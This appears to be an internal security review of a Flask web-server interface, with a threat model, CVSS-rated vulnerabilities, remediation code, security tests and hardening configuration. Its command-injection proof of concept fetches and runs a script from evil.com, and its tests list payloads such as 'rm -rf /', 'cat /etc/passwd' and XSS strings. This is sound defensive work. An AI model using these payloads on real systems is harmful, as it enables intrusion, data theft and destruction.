# Security Analysis - Web Server Interface

**Document:** Security Implementation Guide
**Issue:** #1 - Web Server Interface
**Author:** Colin - Security Engineer
**Date:** 2025-10-09
**Classification:** INTERNAL USE ONLY

---

## Table of Contents

1. [Overview](#overview)
2. [Threat Model](#threat-model)
3. [Critical Vulnerabilities](#critical-vulnerabilities)
4. [Security Controls](#security-controls)
5. [Remediation Guide](#remediation-guide)
6. [Security Testing](#security-testing)
7. [Deployment Security](#deployment-security)

---

## Overview

This document provides a comprehensive security analysis of the SDLC Framework Web Server Interface, detailing identified vulnerabilities, threat modeling, and step-by-step remediation guidance.

### Security Posture: CRITICAL RISK ⚠️

**Current State:** NOT PRODUCTION READY
**Risk Level:** HIGH
**Required Actions:** 6 Critical, 3 High Priority

---

## Threat Model

### Attack Surface

1. **Network Exposed:**
   - HTTP API endpoints (7 total)
   - Static file serving
   - WebSocket potential (future)

2. **User Input Points:**
   - Project path (filesystem interaction)
   - Project configuration (max_turns, git_enabled)
   - Project IDs (UUID lookup)
   - Log file requests

3. **System Resources:**
   - Process spawning (subprocess)
   - File system access (read/write)
   - Memory (log file loading)
   - CPU (process management)

### Threat Actors

1. **External Attacker (Internet-facing deployment):**
   - Remote Code Execution attempts
   - Data exfiltration
   - Denial of Service
   - Reconnaissance

2. **Malicious Insider:**
   - Unauthorized project access
   - Log file access
   - Process manipulation
   - Data tampering

3. **Compromised Account:**
   - Lateral movement
   - Privilege escalation
   - Persistence establishment

### Attack Vectors

```
┌─────────────────────────────────────────────────────────┐
│                    Attack Vectors                        │
├─────────────────────────────────────────────────────────┤
│                                                          │
│  1. Command Injection                                    │
│     ├─ Via project_path parameter                       │
│     ├─ Via subprocess.Popen                              │
│     └─ Impact: RCE, Full System Compromise              │
│                                                          │
│  2. Path Traversal                                       │
│     ├─ Via log_path retrieval                           │
│     ├─ Via file read operations                         │
│     └─ Impact: Arbitrary File Read                      │
│                                                          │
│  3. Unauthenticated Access                               │
│     ├─ No authentication on any endpoint                │
│     ├─ No authorization checks                          │
│     └─ Impact: Full API Access                          │
│                                                          │
│  4. Resource Exhaustion                                  │
│     ├─ Unbounded log file reads                         │
│     ├─ Unlimited project creation                       │
│     └─ Impact: Denial of Service                        │
│                                                          │
│  5. Information Disclosure                               │
│     ├─ Verbose error messages                           │
│     ├─ Stack traces to client                           │
│     └─ Impact: Intelligence Gathering                   │
│                                                          │
└─────────────────────────────────────────────────────────┘
```

---

## Critical Vulnerabilities

### CVE-STYLE ANALYSIS

#### VULN-001: Command Injection in Process Spawning

**CVSS v3.1 Score:** 9.8 (Critical)
**Vector:** CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H

**Description:**
The ProcessManager.start_project() method passes unsanitized user input directly to subprocess.Popen, allowing command injection attacks.

**Proof of Concept:**
```python
# Attacker sends malicious payload
POST /api/projects
{
  "path": "/tmp/test; wget http://evil.com/malware.sh -O /tmp/m.sh; bash /tmp/m.sh",
  "max_turns": 100
}

# Resulting command execution:
# python3 run_sdlc.py --project-path /tmp/test; wget http://evil.com/malware.sh -O /tmp/m.sh; bash /tmp/m.sh --max-turns 100 --daemon
```

**Exploitation Difficulty:** Trivial
**Authentication Required:** No
**User Interaction Required:** No

**Remediation:**
```python
import re
from pathlib import Path

class ProcessManager:
    ALLOWED_PROJECT_BASES = [
        Path('/Users/shanespeering/Dev'),
        Path('/opt/sdlc/projects'),
        Path('/home/sdlc/projects')
    ]

    def _validate_project_path(self, project_path: str) -> Path:
        """
        Validate project path against security criteria.

        Args:
            project_path: User-supplied project path

        Returns:
            Validated Path object

        Raises:
            ValueError: If path is invalid or unsafe
        """
        # Reject obviously malicious input
        if any(char in project_path for char in [';', '|', '&', '`', '$', '(', ')', '\n', '\r']):
            raise ValueError("Path contains forbidden characters")

        # Convert to absolute path
        try:
            path = Path(project_path).resolve()
        except Exception as e:
            raise ValueError(f"Invalid path format: {e}")

        # Check if path exists
        if not path.exists():
            raise ValueError("Path does not exist")

        # Check if path is a directory
        if not path.is_dir():
            raise ValueError("Path is not a directory")

        # Verify path is under allowed bases
        is_allowed = any(
            path.is_relative_to(base) or str(path).startswith(str(base))
            for base in self.ALLOWED_PROJECT_BASES
        )

        if not is_allowed:
            raise ValueError(f"Path not in allowed directories: {path}")

        # Additional: Check for symlink attacks
        if path.is_symlink():
            real_path = path.resolve()
            is_allowed = any(
                real_path.is_relative_to(base)
                for base in self.ALLOWED_PROJECT_BASES
            )
            if not is_allowed:
                raise ValueError("Symlink points outside allowed directories")

        return path

    def start_project(
        self,
        project_path: str,
        max_turns: int = 200,
        git_enabled: bool = False
    ) -> Tuple[int, str]:
        """Launch SDLC process with validated input."""
        # Validate path first
        validated_path = self._validate_project_path(project_path)

        # Validate max_turns
        if not isinstance(max_turns, int) or max_turns < 1 or max_turns > 1000:
            raise ValueError("max_turns must be between 1 and 1000")

        # Use validated path string
        safe_path = str(validated_path)

        # Build command with validated inputs
        cmd = [
            'python3',
            run_script,
            '--project-path', safe_path,  # Now validated
            '--max-turns', str(max_turns),
            '--daemon'
        ]

        if git_enabled:
            cmd.append('--git')

        # ... rest of implementation
```

---

#### VULN-002: Path Traversal in Log Retrieval

**CVSS v3.1 Score:** 7.5 (High)
**Vector:** CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N

**Description:**
The get_project_logs endpoint reads files without validating the path is within the logs directory, allowing arbitrary file read.

**Proof of Concept:**
```python
# Attacker manipulates database or finds project with malicious log_path
# Database entry:
{
  "id": "abc123",
  "log_path": "/etc/passwd"
}

# Request:
GET /api/projects/abc123/logs

# Response:
{
  "logs": "root:x:0:0:root:/root:/bin/bash\n..."
}
```

**Exploitation Difficulty:** Low (requires database access or injection)
**Authentication Required:** No
**User Interaction Required:** No

**Remediation:**
```python
import os
from pathlib import Path

class LogValidator:
    """Validates log file paths for security."""

    def __init__(self, logs_directory: str):
        self.logs_dir = Path(logs_directory).resolve()

    def validate_log_path(self, log_path: str) -> Path:
        """
        Validate log path is within allowed directory.

        Args:
            log_path: Path to validate

        Returns:
            Validated Path object

        Raises:
            ValueError: If path is invalid or unsafe
        """
        if not log_path:
            raise ValueError("Log path is empty")

        # Resolve to absolute path
        try:
            real_path = Path(log_path).resolve()
        except Exception as e:
            raise ValueError(f"Invalid log path: {e}")

        # Check path is under logs directory
        if not real_path.is_relative_to(self.logs_dir):
            raise ValueError("Log path outside allowed directory")

        # Verify file exists and is a regular file
        if not real_path.exists():
            raise ValueError("Log file does not exist")

        if not real_path.is_file():
            raise ValueError("Log path is not a file")

        # Additional: Check file extension
        if real_path.suffix not in ['.log', '.txt']:
            raise ValueError("Invalid log file extension")

        return real_path

# In app.py:
log_validator = LogValidator(os.path.join(PROJECT_ROOT, 'logs'))

@app.route('/api/projects/<project_id>/logs', methods=['GET'])
def get_project_logs(project_id: str) -> Tuple[Dict[str, Any], int]:
    """Get project logs with path validation."""
    try:
        project = data_store.get_project(project_id)
        if not project:
            return jsonify({'error': 'Project not found'}), 404

        log_path = project.get('log_path')
        if not log_path:
            return jsonify({'error': 'No log file configured'}), 404

        # Validate path
        validated_path = log_validator.validate_log_path(log_path)

        # Check file size
        file_size = validated_path.stat().st_size
        MAX_LOG_SIZE = 10 * 1024 * 1024  # 10MB

        if file_size > MAX_LOG_SIZE:
            # Return tail only for large files
            from .log_parser import read_log_tail
            logs = '\n'.join(read_log_tail(str(validated_path), lines=1000))
            logger.info(f"Returned tail of large log file: {validated_path}")
        else:
            with open(validated_path, 'r', encoding='utf-8', errors='ignore') as f:
                logs = f.read()

        return jsonify({'logs': logs}), 200

    except ValueError as e:
        logger.warning(f"Invalid log path requested: {e}")
        return jsonify({'error': 'Invalid log file path'}), 400
    except Exception as e:
        logger.error(f"Error reading logs: {e}", exc_info=True)
        return jsonify({'error': 'Failed to read logs'}), 500
```

---

#### VULN-003: Missing Authentication

**CVSS v3.1 Score:** 9.1 (Critical)
**Vector:** CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N

**Description:**
No authentication mechanism exists, allowing anyone with network access to perform all operations.

**Impact:**
- Unauthorized project creation
- Unauthorized process termination
- Unauthorized log access
- Information disclosure
- Resource exhaustion

**Remediation:**

**Phase 1: API Key Authentication (Immediate)**

```python
import secrets
import hashlib
from functools import wraps
from flask import request, jsonify

class APIKeyAuth:
    """Simple API key authentication."""

    def __init__(self):
        # In production: Load from secure storage
        self.api_keys = self._load_api_keys()

    def _load_api_keys(self) -> set:
        """Load API keys from environment or secure storage."""
        key = os.environ.get('SDLC_API_KEY')
        if not key:
            raise RuntimeError("SDLC_API_KEY environment variable not set")

        # Store hashed keys for comparison
        hashed = hashlib.sha256(key.encode()).hexdigest()
        return {hashed}

    def validate_api_key(self, provided_key: str) -> bool:
        """Validate provided API key."""
        if not provided_key:
            return False

        hashed = hashlib.sha256(provided_key.encode()).hexdigest()
        return hashed in self.api_keys

    @staticmethod
    def generate_api_key() -> str:
        """Generate a secure API key."""
        return secrets.token_urlsafe(32)

# Initialize auth
api_auth = APIKeyAuth()

def require_auth(f):
    """Decorator to require API key authentication."""
    @wraps(f)
    def decorated_function(*args, **kwargs):
        # Get API key from header
        api_key = request.headers.get('X-API-Key')

        if not api_key:
            logger.warning(f"Unauthenticated request to {request.path}")
            return jsonify({'error': 'API key required'}), 401

        if not api_auth.validate_api_key(api_key):
            logger.warning(f"Invalid API key for {request.path} from {request.remote_addr}")
            return jsonify({'error': 'Invalid API key'}), 401

        # Log successful auth
        logger.info(f"Authenticated request to {request.path}")

        return f(*args, **kwargs)
    return decorated_function

# Apply to endpoints:
@app.route('/api/projects', methods=['POST'])
@require_auth
def create_project():
    # ...

@app.route('/api/projects/<project_id>', methods=['DELETE'])
@require_auth
def delete_project(project_id: str):
    # ...
```

**Phase 2: JWT Authentication (Production)**

```python
import jwt
from datetime import datetime, timedelta
from flask import request, jsonify
from functools import wraps

class JWTAuth:
    """JWT-based authentication."""

    def __init__(self, secret_key: str):
        self.secret_key = secret_key
        self.algorithm = 'HS256'

    def generate_token(self, user_id: str, expires_in: int = 3600) -> str:
        """Generate JWT token."""
        payload = {
            'user_id': user_id,
            'exp': datetime.utcnow() + timedelta(seconds=expires_in),
            'iat': datetime.utcnow()
        }
        return jwt.encode(payload, self.secret_key, algorithm=self.algorithm)

    def verify_token(self, token: str) -> dict:
        """Verify and decode JWT token."""
        try:
            payload = jwt.decode(token, self.secret_key, algorithms=[self.algorithm])
            return payload
        except jwt.ExpiredSignatureError:
            raise ValueError("Token expired")
        except jwt.InvalidTokenError:
            raise ValueError("Invalid token")

# Initialize
jwt_auth = JWTAuth(os.environ.get('JWT_SECRET_KEY'))

def require_jwt(f):
    """Decorator to require JWT authentication."""
    @wraps(f)
    def decorated_function(*args, **kwargs):
        auth_header = request.headers.get('Authorization')

        if not auth_header or not auth_header.startswith('Bearer '):
            return jsonify({'error': 'Token required'}), 401

        token = auth_header.split(' ')[1]

        try:
            payload = jwt_auth.verify_token(token)
            request.user_id = payload['user_id']
        except ValueError as e:
            logger.warning(f"Invalid token: {e}")
            return jsonify({'error': str(e)}), 401

        return f(*args, **kwargs)
    return decorated_function
```

---

## Security Controls

### Defense in Depth Strategy

```
┌──────────────────────────────────────────────────────┐
│              Security Layers                          │
├──────────────────────────────────────────────────────┤
│                                                       │
│  Layer 1: Network Security                           │
│  ├─ Firewall rules (restrict IP ranges)              │
│  ├─ TLS/SSL (HTTPS only)                             │
│  └─ DDoS protection (rate limiting)                  │
│                                                       │
│  Layer 2: Authentication & Authorization             │
│  ├─ API key or JWT authentication                    │
│  ├─ Role-based access control                        │
│  └─ Session management                               │
│                                                       │
│  Layer 3: Input Validation                           │
│  ├─ Whitelist validation                             │
│  ├─ Type checking                                    │
│  ├─ Bounds checking                                  │
│  └─ Sanitization                                     │
│                                                       │
│  Layer 4: Output Encoding                            │
│  ├─ HTML escaping                                    │
│  ├─ JSON encoding                                    │
│  └─ Error message sanitization                      │
│                                                       │
│  Layer 5: Resource Protection                        │
│  ├─ File size limits                                 │
│  ├─ Rate limiting                                    │
│  ├─ Process isolation                                │
│  └─ Memory limits                                    │
│                                                       │
│  Layer 6: Monitoring & Logging                       │
│  ├─ Audit logging                                    │
│  ├─ Security event detection                         │
│  ├─ Anomaly detection                                │
│  └─ Alerting                                         │
│                                                       │
└──────────────────────────────────────────────────────┘
```

### Required Security Controls

#### 1. Input Validation Framework

```python
from typing import Any, Callable
import re

class InputValidator:
    """Centralized input validation."""

    @staticmethod
    def validate_project_path(path: str) -> str:
        """Validate project path."""
        if not isinstance(path, str):
            raise ValueError("Path must be a string")

        if not path or len(path) > 500:
            raise ValueError("Path length invalid")

        # Reject malicious patterns
        forbidden = [';', '|', '&', '`', '$', '(', ')', '\n', '\r', '\0']
        if any(char in path for char in forbidden):
            raise ValueError("Path contains forbidden characters")

        # Must be absolute path
        if not path.startswith('/'):
            raise ValueError("Path must be absolute")

        return path

    @staticmethod
    def validate_max_turns(value: Any) -> int:
        """Validate max_turns parameter."""
        try:
            turns = int(value)
        except (TypeError, ValueError):
            raise ValueError("max_turns must be an integer")

        if turns < 1 or turns > 1000:
            raise ValueError("max_turns must be between 1 and 1000")

        return turns

    @staticmethod
    def validate_project_id(value: str) -> str:
        """Validate project ID (UUID format)."""
        if not isinstance(value, str):
            raise ValueError("Project ID must be a string")

        # UUID format validation
        uuid_pattern = re.compile(
            r'^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$',
            re.IGNORECASE
        )
        if not uuid_pattern.match(value):
            raise ValueError("Invalid project ID format")

        return value
```

#### 2. Rate Limiting

```python
from flask_limiter import Limiter
from flask_limiter.util import get_remote_address

# Initialize rate limiter
limiter = Limiter(
    app=app,
    key_func=get_remote_address,
    default_limits=["200 per day", "50 per hour"],
    storage_uri="memory://"
)

# Apply to endpoints:
@app.route('/api/projects', methods=['POST'])
@limiter.limit("10 per minute")
@require_auth
def create_project():
    # ...

@app.route('/api/projects/<project_id>', methods=['DELETE'])
@limiter.limit("5 per minute")
@require_auth
def delete_project(project_id: str):
    # ...
```

#### 3. Security Headers

```python
@app.after_request
def set_security_headers(response):
    """Add security headers to all responses."""
    # Content Security Policy
    response.headers['Content-Security-Policy'] = (
        "default-src 'self'; "
        "script-src 'self' https://cdn.tailwindcss.com; "
        "style-src 'self' 'unsafe-inline' https://cdn.tailwindcss.com; "
        "img-src 'self' data:; "
        "font-src 'self'; "
        "connect-src 'self'; "
        "frame-ancestors 'none';"
    )

    # Prevent MIME type sniffing
    response.headers['X-Content-Type-Options'] = 'nosniff'

    # Prevent clickjacking
    response.headers['X-Frame-Options'] = 'DENY'

    # XSS protection
    response.headers['X-XSS-Protection'] = '1; mode=block'

    # HSTS (if HTTPS)
    if request.is_secure:
        response.headers['Strict-Transport-Security'] = (
            'max-age=31536000; includeSubDomains; preload'
        )

    # Referrer policy
    response.headers['Referrer-Policy'] = 'strict-origin-when-cross-origin'

    # Permissions policy
    response.headers['Permissions-Policy'] = (
        'geolocation=(), microphone=(), camera=()'
    )

    return response
```

---

## Security Testing

### Required Security Test Cases

```python
# tests/test_security.py

import pytest
from src.web_server.app import app

class TestSecurityControls:
    """Security-specific tests."""

    @pytest.fixture
    def client(self):
        """Flask test client."""
        app.config['TESTING'] = True
        with app.test_client() as client:
            yield client

    def test_command_injection_prevention(self, client):
        """Test that command injection is prevented."""
        malicious_payloads = [
            "/tmp/test; rm -rf /",
            "/tmp/test | cat /etc/passwd",
            "/tmp/test && whoami",
            "/tmp/test`whoami`",
            "/tmp/test$(whoami)",
        ]

        for payload in malicious_payloads:
            response = client.post('/api/projects',
                json={'path': payload},
                headers={'X-API-Key': 'valid-key'}
            )
            assert response.status_code in [400, 403], \
                f"Command injection not prevented for: {payload}"

    def test_path_traversal_prevention(self, client):
        """Test that path traversal is prevented."""
        malicious_paths = [
            "../../../etc/passwd",
            "/etc/passwd",
            "../../sensitive/file",
            "/var/log/auth.log"
        ]

        # Mock project with malicious log path
        for path in malicious_paths:
            # Attempt to read arbitrary file
            # Should be blocked by path validation
            pass  # Implement based on your test setup

    def test_authentication_required(self, client):
        """Test that authentication is enforced."""
        protected_endpoints = [
            ('/api/projects', 'POST'),
            ('/api/projects/abc123', 'DELETE'),
        ]

        for endpoint, method in protected_endpoints:
            if method == 'POST':
                response = client.post(endpoint, json={})
            else:
                response = client.delete(endpoint)

            assert response.status_code == 401, \
                f"Authentication not required for {method} {endpoint}"

    def test_rate_limiting(self, client):
        """Test that rate limiting is enforced."""
        # Make multiple requests rapidly
        responses = []
        for _ in range(100):
            response = client.get('/api/health')
            responses.append(response.status_code)

        # Should eventually get 429 Too Many Requests
        assert 429 in responses, "Rate limiting not enforced"

    def test_xss_prevention(self, client):
        """Test that XSS is prevented in responses."""
        xss_payloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "javascript:alert('XSS')"
        ]

        for payload in xss_payloads:
            # Send XSS in various inputs
            response = client.post('/api/projects',
                json={'path': payload},
                headers={'X-API-Key': 'valid-key'}
            )

            # Check response doesn't contain unescaped payload
            assert payload not in response.get_data(as_text=True), \
                f"XSS payload not escaped: {payload}"

    def test_security_headers_present(self, client):
        """Test that security headers are set."""
        response = client.get('/')

        required_headers = [
            'Content-Security-Policy',
            'X-Content-Type-Options',
            'X-Frame-Options',
            'X-XSS-Protection',
            'Referrer-Policy'
        ]

        for header in required_headers:
            assert header in response.headers, \
                f"Missing security header: {header}"

    def test_cors_configured_properly(self, client):
        """Test CORS is not wildcard."""
        response = client.options('/api/projects',
            headers={'Origin': 'http://evil.com'}
        )

        # Should not allow arbitrary origins
        if 'Access-Control-Allow-Origin' in response.headers:
            assert response.headers['Access-Control-Allow-Origin'] != '*', \
                "CORS allows wildcard origin"
```

---

## Deployment Security

### Production Deployment Checklist

- [ ] **Environment Variables Set:**
  - [ ] `SDLC_API_KEY` or `JWT_SECRET_KEY`
  - [ ] `ALLOWED_PROJECT_BASES`
  - [ ] `SECRET_KEY` (Flask)
  - [ ] `DEBUG=False`

- [ ] **HTTPS Configured:**
  - [ ] Valid SSL/TLS certificate
  - [ ] HTTP redirects to HTTPS
  - [ ] HSTS enabled

- [ ] **Firewall Rules:**
  - [ ] Only necessary ports open (443, not 5000)
  - [ ] IP whitelisting if applicable
  - [ ] DDoS protection enabled

- [ ] **Access Controls:**
  - [ ] File permissions set (logs directory, data directory)
  - [ ] Process runs as non-root user
  - [ ] Directory permissions restricted

- [ ] **Monitoring Enabled:**
  - [ ] Security event logging
  - [ ] Failed authentication alerts
  - [ ] Resource usage monitoring
  - [ ] Log aggregation configured

- [ ] **Secrets Management:**
  - [ ] No secrets in code
  - [ ] Secrets stored in vault (e.g., HashiCorp Vault)
  - [ ] Environment variables encrypted
  - [ ] Rotate secrets regularly

---

## Secure Configuration Examples

### Production Flask Configuration

```python
# config/production.py

import os
from datetime import timedelta

class ProductionConfig:
    """Production security configuration."""

    # Flask
    DEBUG = False
    TESTING = False
    SECRET_KEY = os.environ.get('SECRET_KEY')

    # Security
    SESSION_COOKIE_SECURE = True
    SESSION_COOKIE_HTTPONLY = True
    SESSION_COOKIE_SAMESITE = 'Lax'
    PERMANENT_SESSION_LIFETIME = timedelta(hours=1)

    # CORS
    CORS_ORIGINS = os.environ.get('CORS_ORIGINS', '').split(',')

    # Rate Limiting
    RATELIMIT_STORAGE_URL = os.environ.get('REDIS_URL', 'memory://')

    # File Upload
    MAX_CONTENT_LENGTH = 10 * 1024 * 1024  # 10MB

    # Allowed Project Bases
    ALLOWED_PROJECT_BASES = os.environ.get(
        'ALLOWED_PROJECT_BASES',
        '/opt/sdlc/projects'
    ).split(',')

# Load config
app.config.from_object('config.production.ProductionConfig')
```

### Nginx Reverse Proxy Configuration

```nginx
# /etc/nginx/sites-available/sdlc-framework

upstream sdlc_app {
    server 127.0.0.1:5000;
}

server {
    listen 80;
    server_name sdlc.yourdomain.com;

    # Redirect to HTTPS
    return 301 https://$server_name$request_uri;
}

server {
    listen 443 ssl http2;
    server_name sdlc.yourdomain.com;

    # SSL Configuration
    ssl_certificate /etc/letsencrypt/live/sdlc.yourdomain.com/fullchain.pem;
    ssl_certificate_key /etc/letsencrypt/live/sdlc.yourdomain.com/privkey.pem;
    ssl_protocols TLSv1.2 TLSv1.3;
    ssl_ciphers HIGH:!aNULL:!MD5;
    ssl_prefer_server_ciphers on;

    # Security Headers
    add_header Strict-Transport-Security "max-age=31536000; includeSubDomains; preload" always;
    add_header X-Frame-Options "DENY" always;
    add_header X-Content-Type-Options "nosniff" always;
    add_header X-XSS-Protection "1; mode=block" always;

    # Rate Limiting
    limit_req_zone $binary_remote_addr zone=api_limit:10m rate=10r/s;
    limit_req zone=api_limit burst=20 nodelay;

    # Proxy Configuration
    location / {
        proxy_pass http://sdlc_app;
        proxy_set_header Host $host;
        proxy_set_header X-Real-IP $remote_addr;
        proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
        proxy_set_header X-Forwarded-Proto $scheme;

        # Timeouts
        proxy_connect_timeout 30s;
        proxy_send_timeout 30s;
        proxy_read_timeout 30s;

        # Buffer settings
        proxy_buffering on;
        proxy_buffer_size 4k;
        proxy_buffers 8 4k;
    }

    # Static files
    location /static/ {
        alias /opt/sdlc/src/web_server/static/;
        expires 1d;
        add_header Cache-Control "public, immutable";
    }

    # Health check endpoint (no auth required)
    location /api/health {
        proxy_pass http://sdlc_app/api/health;
        access_log off;
    }
}
```

### Systemd Service Configuration

```ini
# /etc/systemd/system/sdlc-framework.service

[Unit]
Description=SDLC Framework Web Server
After=network.target

[Service]
Type=simple
User=sdlc
Group=sdlc
WorkingDirectory=/opt/sdlc
Environment="PATH=/opt/sdlc/venv/bin"
EnvironmentFile=/etc/sdlc/environment
ExecStart=/opt/sdlc/venv/bin/python -m src.web_server.app

# Security hardening
NoNewPrivileges=true
PrivateTmp=true
ProtectSystem=strict
ProtectHome=true
ReadWritePaths=/opt/sdlc/logs /opt/sdlc/data

# Resource limits
LimitNOFILE=4096
LimitNPROC=512

# Restart policy
Restart=on-failure
RestartSec=10s

[Install]
WantedBy=multi-user.target
```

---

## Incident Response Plan

### Security Incident Procedures

1. **Detection:**
   - Monitor logs for suspicious activity
   - Set up alerts for security events
   - Regular security audits

2. **Containment:**
   - Isolate affected systems
   - Block malicious IP addresses
   - Revoke compromised credentials

3. **Investigation:**
   - Analyze logs
   - Identify attack vector
   - Determine scope of compromise

4. **Remediation:**
   - Apply security patches
   - Fix vulnerabilities
   - Reset credentials

5. **Recovery:**
   - Restore from backups if needed
   - Verify system integrity
   - Resume normal operations

6. **Post-Incident:**
   - Document incident
   - Update security measures
   - Conduct lessons learned

---

## Compliance Considerations

### Data Protection

- **Data at Rest:** Encrypt sensitive data in database
- **Data in Transit:** Use TLS 1.2+ for all communications
- **Data Retention:** Implement log rotation and retention policies
- **Data Access:** Audit all access to sensitive data

### Logging & Auditing

Required audit events:
- Authentication attempts (success/failure)
- Authorization failures
- Resource creation/modification/deletion
- Configuration changes
- Security-relevant errors

---

## Contact & Support

**Security Issues:** Report to Colin (Security Engineer)
**Emergency:** [Emergency contact procedure]
**Documentation:** This document and associated CODE_REVIEW.md

---

**Document Version:** 1.0
**Last Updated:** 2025-10-09
**Next Review:** 2025-11-09
